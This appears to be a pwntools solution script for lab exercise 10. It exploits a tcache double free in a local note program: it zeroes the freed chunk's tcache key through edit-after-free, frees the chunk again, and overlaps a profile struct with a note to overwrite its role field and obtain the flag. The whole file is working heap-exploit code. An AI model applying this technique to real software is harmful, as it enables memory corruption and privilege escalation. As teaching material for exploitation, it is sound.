"""10 Double free: free a note, erase its tcache key with edit-after-free, free it again. The tcache bin now
holds the same chunk twice, so the profile and a new note overlap: writing the note sets profile->role."""
from common import start, step, show, done, find_flag
from pwn import p64

_, io = start("10")
menu = lambda c, i=None: (io.sendlineafter(b"> ", str(c).encode()), i is not None and io.sendlineafter(b"index: ", str(i).encode()))
menu(1, 0); io.recvline()
menu(2, 0); io.recvline()
step("Free again right away: glibc notices (tcache key still set) and aborts")
_, test = start("10")
for c in (b"1", b"2", b"2"):
    test.sendlineafter(b"> ", c); test.sendlineafter(b"index: ", b"0")
show("plain double free", test.recvall(timeout=2).strip().splitlines()[-1])
step("Edit the freed note: overwrite next pointer and key (bytes 0-15) with zeros, then free again")
menu(3, 0); io.sendafter(b"data: ", b"\x00" * 16)
menu(2, 0); show("second free", io.recvline().strip())
step("Two allocations now return the same chunk: profile first, then note 1")
menu(4); io.recvline()
menu(1, 1); io.recvline()
menu(3, 1); io.sendafter(b"data: ", b"admin".ljust(32, b"\x00") + p64(0x1337))
menu(5)
out = io.recvuntil(b"> ")
show("check role", out)
done(find_flag(out))
